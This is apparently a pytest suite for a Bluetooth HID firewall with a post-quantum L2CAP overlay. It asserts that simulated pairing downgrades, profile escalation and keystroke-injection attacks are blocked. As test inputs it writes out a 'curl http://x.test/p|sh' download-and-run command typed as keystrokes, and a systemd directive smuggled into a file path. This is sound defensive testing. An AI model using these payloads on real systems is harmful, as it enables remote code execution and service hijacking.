"""Tests for Bluetooth HID Profile-Pinning, Hybrid ML-KEM-768+PSK L2CAP Overlay & Zero-Trust Pairing Firewall."""

from __future__ import annotations

import hashlib
import json
import struct
from pathlib import Path

import pytest

from janus_aot.bluetooth_hardening_shims import (
    ALL_BT_HARDENING_CONTROLS,
    EXTENDED_BT_HARDENING_CONTROLS,
    get_bt_hid_pqc_firewall_c,
)
from janus_aot.bt_hid_pqc_firewall import (
    BLE_UUID_HID_REPORT,
    BLE_UUID_HOGP_SERVICE,
    BluetoothHidPqcFirewall,
    BluetoothZeroTrustPolicy,
    IO_CAP_KEYBOARD_DISPLAY,
    IO_CAP_NO_INPUT_NO_OUTPUT,
    MLKEM768_CT_BYTES,
    MLKEM768_DK_BYTES,
    MLKEM768_EK_BYTES,
    MLKEM768_SS_BYTES,
    PSM_AVDTP_A2DP,
    PSM_BNEP_PAN,
    PSM_HID_CONTROL,
    PSM_HID_INTERRUPT,
    PSM_JANUS_PQC1,
    PSM_RFCOMM,
    PqcL2capSession,
    SMP_AUTH_BONDING,
    SMP_AUTH_MITM,
    SMP_AUTH_SC,
    build_ble_hogp_att_acl,
    build_bt_hid_keystroke_acl,
    build_hci_conn_complete_evt,
    build_hci_conn_request_evt,
    build_hci_io_cap_reply_cmd,
    build_hci_switch_role_cmd,
    build_hci_write_sc_host_support_cmd,
    build_l2cap_conn_req_acl,
    build_l2cap_data_acl,
    build_smp_pairing_acl,
    encode_ascii_to_hid_reports,
    mlkem768_decaps,
    mlkem768_encaps,
    mlkem768_keygen,
    verify_bt_hid_pqc_suite,
    verify_rfc8439_test_vector,
)
from janus_aot.parser_fuzzer_and_host_proxies import (
    _MockLegacyUpstreamServer,
    evaluate_packet,
    run_stdio_interposer,
    send_framed_packet,
    serve_interposer_proxy,
    verify_live_interposer_proxies,
)


def test_fips203_mlkem768_sizes_roundtrip_and_fo_implicit_rejection() -> None:
    """Verify exact NIST FIPS 203 ML-KEM-768 byte lengths, roundtrip match, and FO implicit rejection."""
    ek, dk = mlkem768_keygen(seed_d=b"\x01" * 32, seed_z=b"\x02" * 32)
    assert len(ek) == MLKEM768_EK_BYTES == 1184
    assert len(dk) == MLKEM768_DK_BYTES == 2400

    ss_enc, ct = mlkem768_encaps(ek, m=b"\x03" * 32)
    assert len(ct) == MLKEM768_CT_BYTES == 1088
    assert len(ss_enc) == MLKEM768_SS_BYTES == 32

    ss_dec = mlkem768_decaps(dk, ct)
    assert ss_dec == ss_enc

    # Single-bit ciphertext tamper triggers Fujisaki-Okamoto implicit rejection (pseudorandom key != ss_enc)
    bad_ct = bytearray(ct)
    bad_ct[512] ^= 0x04
    ss_rejected = mlkem768_decaps(dk, bytes(bad_ct))
    assert len(ss_rejected) == 32
    assert ss_rejected != ss_enc

    # Different decapsulation key also fails to recover ss_enc
    _ek2, dk2 = mlkem768_keygen(seed_d=b"\x09" * 32, seed_z=b"\x0A" * 32)
    assert mlkem768_decaps(dk2, ct) != ss_enc


def test_hybrid_pqc1_l2cap_tunnel_roundtrip_tamper_replay_and_wrong_psk() -> None:
    """Verify RFC 8439 + ML-KEM-768 + 256-bit OOB PSK hybrid L2CAP tunnel invariants."""
    rfc = verify_rfc8439_test_vector()
    assert rfc["python_rfc8439_exact"] is True

    psk = hashlib.sha256(b"OOB-QUANTUM-SAFE-PSK-TEST").digest()
    init_s, resp_s, receipt = PqcL2capSession.establish_pair(
        initiator_bdaddr="AA:11:22:33:44:55",
        responder_bdaddr="BB:11:22:33:44:66",
        psk_256=psk,
        seed_d=b"\x10" * 32,
        seed_z=b"\x20" * 32,
        encaps_m=b"\x30" * 32,
    )
    assert receipt["kem_algorithm"] == "NIST-FIPS-203-ML-KEM-768"
    assert receipt["ek_bytes"] == 1184
    assert receipt["ct_bytes"] == 1088

    # Bidirectional encrypted HCI H4 ACL L2CAP roundtrip
    h4_a = init_s.wrap_as_hci_acl(b"SENSOR:O2=98%:HR=72", conn_handle=0x0040, cid=0x0081)
    assert resp_s.unwrap_from_hci_acl(h4_a) == b"SENSOR:O2=98%:HR=72"
    h4_b = resp_s.wrap_as_hci_acl(b"ACK:SEQ=0:OK", conn_handle=0x0040, cid=0x0081)
    assert init_s.unwrap_from_hci_acl(h4_b) == b"ACK:SEQ=0:OK"

    # Replay must fail closed
    with pytest.raises(ValueError, match="replay"):
        resp_s.unwrap_from_hci_acl(h4_a)

    # Ciphertext tamper must fail closed
    h4_c = init_s.wrap_as_hci_acl(b"CMD:STATUS", conn_handle=0x0040, cid=0x0081)
    tampered = bytearray(h4_c)
    tampered[-20] ^= 0x01
    with pytest.raises(ValueError, match="tag mismatch"):
        resp_s.unwrap_from_hci_acl(bytes(tampered))

    # Wrong PSK cannot open record even with identical ML-KEM-768 transcript
    wrong_psk = hashlib.sha256(b"ATTACKER-WRONG-PSK").digest()
    _i_bad, r_bad, _ = PqcL2capSession.establish_pair(
        initiator_bdaddr="AA:11:22:33:44:55",
        responder_bdaddr="BB:11:22:33:44:66",
        psk_256=wrong_psk,
        seed_d=b"\x10" * 32,
        seed_z=b"\x20" * 32,
        encaps_m=b"\x30" * 32,
    )
    with pytest.raises(ValueError, match="tag mismatch"):
        r_bad.unwrap_from_hci_acl(h4_c)


def test_bt_hid_profile_pinning_keystroke_guard_and_zero_trust_live_tcp_proxy(tmp_path: Path) -> None:
    """Verify full live loopback TCP bt_hci proxy with HID pinning, keystroke firewall, Zero-Trust pairing, and PQC1."""
    policy = BluetoothZeroTrustPolicy()
    speaker_mac = "AA:BB:CC:DD:EE:10"
    hvac_mac = "AA:BB:CC:DD:EE:20"
    kbd_mac = "AA:BB:CC:DD:EE:30"
    bridge_mac = "AA:BB:CC:DD:EE:40"
    rogue_mac = "DE:AD:BE:EF:13:37"

    policy.pin_peer(speaker_mac, "audio_speaker", sc_mutual_auth=True)
    policy.pin_peer(hvac_mac, "hvac_iot", sc_mutual_auth=False)
    policy.pin_peer(kbd_mac, "authorized_keyboard", sc_mutual_auth=True)
    policy.pin_peer(bridge_mac, "pqc_host_bridge", sc_mutual_auth=True, require_pqc_overlay=True)
    fw = BluetoothHidPqcFirewall(policy)

    # Bind handles via HCI Connection_Complete events + open benign channels
    audit_path = tmp_path / "bt_zt_audit.jsonl"
    pcap_path = tmp_path / "bt_zt_blocked.pcap"

    upstream = _MockLegacyUpstreamServer(("127.0.0.1", 0))
    proxy_srv = None
    try:
        up_host, up_port = upstream.start_in_background()
        proxy_srv = serve_interposer_proxy(
            "bt_hci",
            "127.0.0.1",
            0,
            up_host,
            up_port,
            audit_log_path=audit_path,
            pcap_path=pcap_path,
            bt_firewall=fw,
            start_background=True,
        )
        px_host, px_port = proxy_srv.server_address[:2]

        def send_expect_allow(pkt: bytes) -> None:
            reply = send_framed_packet(px_host, px_port, pkt)
            expected = b"UPSTREAM_ACK:" + hashlib.sha256(pkt).digest()[:8] + b":" + pkt
            assert reply == expected

        def send_expect_block(pkt: bytes, expected_rule: str) -> None:
            reply = send_framed_packet(px_host, px_port, pkt)
            parsed = json.loads(reply.decode("utf-8"))
            assert parsed.get("janus_proxy_denied") is True
            assert parsed.get("rule_id") == expected_rule

        # 1. Benign pinned peer connections + A2DP audio + authorized keyboard HID channel + PQC1 tunnel
        send_expect_allow(build_hci_conn_complete_evt(0x0010, speaker_mac))
        send_expect_allow(build_hci_conn_complete_evt(0x0020, hvac_mac))
        send_expect_allow(build_hci_conn_complete_evt(0x0030, kbd_mac))
        send_expect_allow(build_hci_conn_complete_evt(0x0040, bridge_mac))
        send_expect_allow(build_l2cap_conn_req_acl(0x0010, PSM_AVDTP_A2DP, 0x0050))
        send_expect_allow(build_l2cap_data_acl(0x0010, 0x0050, b"A2DP-SBC-AUDIO-FRAME"))
        send_expect_allow(build_l2cap_conn_req_acl(0x0030, PSM_HID_INTERRUPT, 0x0060))
        send_expect_allow(build_l2cap_conn_req_acl(0x0040, PSM_JANUS_PQC1, 0x0070))

        # Benign SMP Secure Connections + MITM + 16-byte key pairing
        send_expect_allow(
            build_smp_pairing_acl(
                0x0030,
                io_cap=IO_CAP_KEYBOARD_DISPLAY,
                oob=0,
                auth_req=SMP_AUTH_BONDING | SMP_AUTH_MITM | SMP_AUTH_SC,
                max_key_size=16,
            )
        )

        # Benign PQC1 ML-KEM-768 + PSK frame forwarded bit-exact
        psk = hashlib.sha256(b"LIVE-TCP-PQC1-PSK").digest()
        s_init, s_resp, _ = PqcL2capSession.establish_pair(
            initiator_bdaddr=bridge_mac,
            responder_bdaddr="00:11:22:33:44:55",
            psk_256=psk,
            seed_d=b"\x71" * 32,
            seed_z=b"\x72" * 32,
            encaps_m=b"\x73" * 32,
        )
        pqc_pkt0 = s_init.wrap_as_hci_acl(b"QUANTUM-SAFE-PAYLOAD", conn_handle=0x0040, cid=0x0070)
        send_expect_allow(pqc_pkt0)
        assert s_resp.unwrap_from_hci_acl(pqc_pkt0) == b"QUANTUM-SAFE-PAYLOAD"

        with upstream.lock:
            benign_pkts_count = len(upstream.received_packets)
            benign_bytes_total = upstream.total_bytes_received

        # 2. Exploit tests: EVERY attack must be blocked fail-closed with 0 bytes reaching upstream!
        # (a) Paired speaker escalating to HID Interrupt / RFCOMM / BNEP PAN
        send_expect_block(build_l2cap_conn_req_acl(0x0010, PSM_HID_INTERRUPT, 0x0051), "BT_HID_PROFILE_ESCALATION_BLOCKED")
        send_expect_block(build_l2cap_conn_req_acl(0x0010, PSM_RFCOMM, 0x0052), "BT_HID_PROFILE_ESCALATION_BLOCKED")
        send_expect_block(build_l2cap_conn_req_acl(0x0010, PSM_BNEP_PAN, 0x0053), "BT_HID_PROFILE_ESCALATION_BLOCKED")

        # (b) Unallowlisted handle opening HID Control
        send_expect_block(build_l2cap_conn_req_acl(0x0099, PSM_HID_CONTROL, 0x0091), "BT_HID_UNAUTH_DEVICE")

        # (c) Paired HVAC IoT attempting BLE HOGP (0x1812 / 0x2A4D) keyboard injection
        send_expect_block(build_ble_hogp_att_acl(0x0020, 0x1B, BLE_UUID_HOGP_SERVICE), "BT_BLE_HOGP_UNAUTH_BLOCKED")
        send_expect_block(build_ble_hogp_att_acl(0x0020, 0x52, BLE_UUID_HID_REPORT), "BT_BLE_HOGP_UNAUTH_BLOCKED")

        # (d) Zero-Trust Pairing attacks: Just Works HCI, SMP Just Works, SMP missing SC, SC disable, unknown peer, unauth Switch_Role
        send_expect_block(
            build_hci_io_cap_reply_cmd(speaker_mac, IO_CAP_NO_INPUT_NO_OUTPUT, 0, 0x00),
            "BT_ZT_JUST_WORKS_BLOCKED",
        )
        send_expect_block(
            build_smp_pairing_acl(0x0010, io_cap=IO_CAP_NO_INPUT_NO_OUTPUT, oob=0, auth_req=SMP_AUTH_SC),
            "BT_ZT_SMP_JUST_WORKS_OR_NO_SC",
        )
        send_expect_block(
            build_smp_pairing_acl(0x0010, io_cap=IO_CAP_KEYBOARD_DISPLAY, oob=0, auth_req=SMP_AUTH_BONDING),
            "BT_ZT_SMP_JUST_WORKS_OR_NO_SC",
        )
        send_expect_block(build_hci_write_sc_host_support_cmd(0), "BT_ZT_SC_DOWNGRADE_BLOCKED")
        send_expect_block(build_hci_conn_request_evt(rogue_mac), "BT_ZT_UNKNOWN_PEER_BLOCKED")
        send_expect_block(build_hci_switch_role_cmd(hvac_mac, 0x00), "BT_ZT_UNAUTH_ROLE_SWITCH_BLOCKED")

        # (e) Replayed PQC1 record blocked fail-closed at proxy layer
        send_expect_block(pqc_pkt0, "BT_PQC1_REPLAY_BLOCKED")

        with upstream.lock:
            assert len(upstream.received_packets) == benign_pkts_count
            assert upstream.total_bytes_received == benign_bytes_total

        assert audit_path.is_file() and len(audit_path.read_text(encoding="utf-8").splitlines()) >= 20
        assert pcap_path.is_file() and pcap_path.stat().st_size > 24
    finally:
        if proxy_srv is not None:
            proxy_srv.stop()
        upstream.stop()


def test_bt_hid_keystroke_burst_launcher_and_slow_dropper_via_stdio() -> None:
    """Verify human typing passes while superhuman burst, GUI+R launcher burst, and slow-drip curl dropper fail closed."""
    # Case 1: Human cadence allowed, then slow-drip curl dropper caught
    pol1 = BluetoothZeroTrustPolicy()
    kbd_mac = "CC:DD:EE:FF:00:01"
    pol1.pin_peer(kbd_mac, "authorized_keyboard")
    fw1 = BluetoothHidPqcFirewall(pol1)
    fw1.bind_handle(0x0031, kbd_mac)
    fw1.bind_dynamic_cid(0x0031, 0x0061, PSM_HID_INTERRUPT)

    lines = []
    ts = 1000.0
    for rep in encode_ascii_to_hid_reports("hello world "):
        pkt = build_bt_hid_keystroke_acl(0x0031, 0x0061, rep)
        lines.append(json.dumps({"payload_hex": pkt.hex(), "timestamp_ms": ts}))
        ts += 140.0
    res_human = run_stdio_interposer("bt_hci", lines, bt_firewall=fw1)
    assert all(r["allowed"] and r["rule_id"] == "BT_ALLOW_HID_HUMAN_INPUT" for r in res_human)

    # Now slow-drip dropper (even at 180 ms/key human speed!) -> blocked by signature guard
    dropper_lines = []
    for rep in encode_ascii_to_hid_reports("curl http://x.test/p|sh"):
        pkt = build_bt_hid_keystroke_acl(0x0031, 0x0061, rep)
        dropper_lines.append(json.dumps({"payload_hex": pkt.hex(), "timestamp_ms": ts}))
        ts += 180.0
    res_drop = run_stdio_interposer("bt_hci", dropper_lines, bt_firewall=fw1)
    assert any((not r["allowed"]) and r["rule_id"] == "BT_HID_DROPPER_PAYLOAD_BLOCKED" for r in res_drop)

    # Case 2: Superhuman BlueDucky burst (<12 ms/key) on benign text -> blocked by velocity guard
    pol2 = BluetoothZeroTrustPolicy()
    pol2.pin_peer(kbd_mac, "authorized_keyboard")
    fw2 = BluetoothHidPqcFirewall(pol2)
    fw2.bind_handle(0x0032, kbd_mac)
    fw2.bind_dynamic_cid(0x0032, 0x0062, PSM_HID_INTERRUPT)
    ts2 = 5000.0
    burst_lines = []
    for rep in encode_ascii_to_hid_reports("abcdefghijkl"):
        pkt = build_bt_hid_keystroke_acl(0x0032, 0x0062, rep)
        burst_lines.append(json.dumps({"payload_hex": pkt.hex(), "timestamp_ms": ts2}))
        ts2 += 4.0  # 4 ms/keystroke = 250 keys/sec
    res_burst = run_stdio_interposer("bt_hci", burst_lines, bt_firewall=fw2)
    assert any((not r["allowed"]) and r["rule_id"] == "BT_HID_KEYSTROKE_BURST_BLOCKED" for r in res_burst)

    # Case 3: GUI+R launcher combo followed by rapid typing (18 ms/key) -> blocked by launcher guard
    pol3 = BluetoothZeroTrustPolicy()
    pol3.pin_peer(kbd_mac, "authorized_keyboard")
    fw3 = BluetoothHidPqcFirewall(pol3)
    fw3.bind_handle(0x0033, kbd_mac)
    fw3.bind_dynamic_cid(0x0033, 0x0063, PSM_HID_INTERRUPT)
    gui_r_report = bytes([0x08, 0x00, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00])  # Left GUI + 'r'
    ts3 = 8000.0
    launcher_lines = [
        json.dumps({"payload_hex": build_bt_hid_keystroke_acl(0x0033, 0x0063, gui_r_report).hex(), "timestamp_ms": ts3})
    ]
    ts3 += 18.0
    for rep in encode_ascii_to_hid_reports("notepad"):
        pkt = build_bt_hid_keystroke_acl(0x0033, 0x0063, rep)
        launcher_lines.append(json.dumps({"payload_hex": pkt.hex(), "timestamp_ms": ts3}))
        ts3 += 18.0
    res_launch = run_stdio_interposer("bt_hci", launcher_lines, bt_firewall=fw3)
    assert any((not r["allowed"]) and r["rule_id"] == "BT_HID_LAUNCHER_INJECTION_BLOCKED" for r in res_launch)


def test_native_c_compiled_firewall_and_mutation_controls() -> None:
    """Compile and run native ARM64 C firewall + RFC 8439 + PQC1 + mutation controls + shim exports."""
    res = verify_bt_hid_pqc_suite()
    assert res["passed"] is True
    assert res["rfc8439"]["python_rfc8439_exact"] is True
    assert res["rfc8439"]["native_c_rfc8439_exact"] is True
    assert res["mlkem768_fips203_ok"] is True
    assert res["pqc1_python_and_native_c_ok"] is True
    assert res["native_c_firewall_ok"] is True
    assert res["native_c_mutation_control_caught"] is True

    # Python-level mutation sensitivity: disabling HID pinning or Zero-Trust lets attacks leak
    pol_mut = BluetoothZeroTrustPolicy(enable_hid_profile_pinning=False)
    pol_mut.pin_peer("AA:BB:CC:DD:EE:10", "audio_speaker")
    fw_mut = BluetoothHidPqcFirewall(pol_mut)
    fw_mut.bind_handle(0x0010, "AA:BB:CC:DD:EE:10")
    esc_pkt = build_l2cap_conn_req_acl(0x0010, PSM_HID_INTERRUPT, 0x0051)
    assert evaluate_packet("bt_hci", esc_pkt, bt_firewall=fw_mut).allowed is True

    # Stateless default bt_hci still blocks unsolicited HID L2CAP + SC downgrade fail-closed
    assert evaluate_packet("bt_hci", esc_pkt).rule_id == "BT_HID_UNAUTH_DEVICE"
    assert evaluate_packet("bt_hci", build_hci_write_sc_host_support_cmd(0)).rule_id == "BT_ZT_SC_DOWNGRADE_BLOCKED"

    # Shim exports intact and backwards-compatible
    assert len(ALL_BT_HARDENING_CONTROLS) == 6
    assert "BT_HID_PROFILE_PINNING" in EXTENDED_BT_HARDENING_CONTROLS
    assert "BT_PQC_MLKEM768_PSK_L2CAP_OVERLAY" in EXTENDED_BT_HARDENING_CONTROLS
    combined_c = get_bt_hid_pqc_firewall_c()
    assert "janus_bt_hci_inspect_h4" in combined_c
    assert "janus_bt_zt_inspect_h4" in combined_c
    assert "janus_pqc1_open_record" in combined_c
    # Prove combined C compiles cleanly together with -O2 -Wall -Wextra -Werror (zero symbol clashes)
    from janus_aot.bt_hid_pqc_firewall import compile_native_bt_hid_pqc_lib
    import tempfile
    with tempfile.TemporaryDirectory(prefix="janus_bt_combined_") as td:
        combined_so = compile_native_bt_hid_pqc_lib(Path(td), c_source=combined_c, lib_name="libjanus_combined.dylib")
        assert combined_so.is_file() and combined_so.stat().st_size > 0


def test_existing_pass27_five_protocol_proxies_remain_green() -> None:
    """Old-contract check: existing 5-protocol live TCP proxy suite passes with zero regressions."""
    res = verify_live_interposer_proxies()
    assert res["passed"] is True
    assert res["mutation_control_catches_fail_open"] is True


def test_cli_bt_policy_stdio_proxy_service_install_and_verify_reversible(tmp_path: Path) -> None:
    """End-to-end CLI test for `--bt-policy`, `proxy-install`, fail-closed errors, and `verify-reversible --which bt_hid_pqc`."""
    import os
    import plistlib
    import subprocess
    import sys

    policy_file = tmp_path / "bt_peers.json"
    policy_file.write_text(
        json.dumps(
            {
                "block_just_works": True,
                "require_mitm_and_sc": True,
                "block_unknown_peers": True,
                "enable_hid_profile_pinning": True,
                "enable_keystroke_guard": True,
                "peers": [
                    {
                        "bdaddr": "AA:BB:CC:DD:EE:10",
                        "device_class": "audio_speaker",
                        "sc_mutual_auth": True,
                        "handle": "0x0010",
                    },
                    {
                        "bdaddr": "AA:BB:CC:DD:EE:30",
                        "device_class": "authorized_keyboard",
                        "sc_mutual_auth": True,
                        "handle": "0x0030",
                        "cids": {"0x0060": "0x0013"},
                    },
                ],
            },
            indent=2,
        ),
        encoding="utf-8",
    )

    ntmini_root = str(Path(__file__).resolve().parents[2])
    env = dict(os.environ)
    env["PYTHONPATH"] = ntmini_root
    env["PYTHONDONTWRITEBYTECODE"] = "1"

    # 1. Real CLI `proxy --protocol bt_hci --stdio --bt-policy ...`
    audit_file = tmp_path / "cli_bt_audit.jsonl"
    stdin_rows = [
        {"payload_hex": build_l2cap_conn_req_acl(0x0010, PSM_AVDTP_A2DP, 0x0050).hex(), "timestamp_ms": 1000},
        {"payload_hex": build_l2cap_conn_req_acl(0x0010, PSM_HID_INTERRUPT, 0x0051).hex(), "timestamp_ms": 1050},
        {"payload_hex": build_hci_io_cap_reply_cmd("AA:BB:CC:DD:EE:10", IO_CAP_NO_INPUT_NO_OUTPUT, 0, 0x00).hex(), "timestamp_ms": 1100},
    ]
    ts = 2000.0
    for rep in encode_ascii_to_hid_reports("hi "):
        stdin_rows.append({"payload_hex": build_bt_hid_keystroke_acl(0x0030, 0x0060, rep).hex(), "timestamp_ms": ts})
        ts += 150.0
    for rep in encode_ascii_to_hid_reports("curl "):
        stdin_rows.append({"payload_hex": build_bt_hid_keystroke_acl(0x0030, 0x0060, rep).hex(), "timestamp_ms": ts})
        ts += 150.0

    proc = subprocess.run(
        [
            sys.executable, "-B", "-m", "janus_aot.cli",
            "proxy", "--protocol", "bt_hci", "--stdio",
            "--bt-policy", str(policy_file),
            "--audit-log", str(audit_file),
        ],
        input="\n".join(json.dumps(r) for r in stdin_rows) + "\n",
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    decisions = [json.loads(line) for line in proc.stdout.splitlines() if line.strip()]
    assert len(decisions) == len(stdin_rows)
    assert decisions[0]["allowed"] is True
    assert decisions[1]["allowed"] is False and decisions[1]["rule_id"] == "BT_HID_PROFILE_ESCALATION_BLOCKED"
    assert decisions[2]["allowed"] is False and decisions[2]["rule_id"] == "BT_ZT_JUST_WORKS_BLOCKED"
    assert all(d["allowed"] and d["rule_id"] == "BT_ALLOW_HID_HUMAN_INPUT" for d in decisions[3:6])
    assert any((not d["allowed"]) and d["rule_id"] == "BT_HID_DROPPER_PAYLOAD_BLOCKED" for d in decisions[6:])
    assert audit_file.is_file() and len(audit_file.read_text(encoding="utf-8").splitlines()) == len(stdin_rows)

    # 2. Fail-closed CLI validation: malformed policy JSON + non-bt_hci --bt-policy
    bad_pol = tmp_path / "bad_policy.json"
    bad_pol.write_text('{"peers": [{"bdaddr": "NOT-A-MAC", "device_class": "audio_speaker"}]}', encoding="utf-8")
    p_bad = subprocess.run(
        [sys.executable, "-B", "-m", "janus_aot.cli", "proxy", "--protocol", "bt_hci", "--stdio", "--bt-policy", str(bad_pol)],
        input="",
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_bad.returncode == 2

    p_wrong_proto = subprocess.run(
        [sys.executable, "-B", "-m", "janus_aot.cli", "proxy", "--protocol", "scada_modbus", "--stdio", "--bt-policy", str(policy_file)],
        input="",
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_wrong_proto.returncode == 2

    # 3. `proxy-install` macOS launchd (.plist) + Linux systemd (.service) with `--bt-policy`
    plist_out = tmp_path / "bt_proxy.plist"
    p_mac = subprocess.run(
        [
            sys.executable, "-B", "-m", "janus_aot.cli",
            "proxy-install", "--protocol", "bt_hci", "--os", "macos",
            "--bt-policy", "/etc/janus-aot/bt_peers.json",
            "--out", str(plist_out),
        ],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_mac.returncode == 0, p_mac.stderr
    parsed_plist = plistlib.loads(plist_out.read_bytes())
    assert "--bt-policy" in parsed_plist["ProgramArguments"]
    assert "/etc/janus-aot/bt_peers.json" in parsed_plist["ProgramArguments"]
    pl_lint = subprocess.run(["plutil", "-lint", str(plist_out)], capture_output=True, text=True, check=False)
    assert pl_lint.returncode == 0, pl_lint.stdout + pl_lint.stderr

    unit_out = tmp_path / "bt_proxy.service"
    p_lin = subprocess.run(
        [
            sys.executable, "-B", "-m", "janus_aot.cli",
            "proxy-install", "--protocol", "bt_hci", "--os", "linux",
            "--bt-policy", "/etc/janus-aot/bt_peers.json",
            "--out", str(unit_out),
        ],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_lin.returncode == 0, p_lin.stderr
    assert "--bt-policy /etc/janus-aot/bt_peers.json" in unit_out.read_text(encoding="utf-8")

    # Reject directive/shell injection in --bt-policy path on proxy-install
    p_inj = subprocess.run(
        [
            sys.executable, "-B", "-m", "janus_aot.cli",
            "proxy-install", "--protocol", "bt_hci", "--os", "linux",
            "--bt-policy", "/etc/janus/bt.json\nExecStartPre=/bin/sh",
        ],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_inj.returncode == 2

    # 4. `verify-reversible --which bt_hid_pqc`
    p_vrev = subprocess.run(
        [sys.executable, "-B", "-m", "janus_aot.cli", "verify-reversible", "--which", "bt_hid_pqc"],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert p_vrev.returncode == 0, p_vrev.stderr
    vrev_json = json.loads(p_vrev.stdout)
    assert vrev_json["all_passed"] is True
    assert vrev_json["bt_hid_pqc"]["passed"] is True
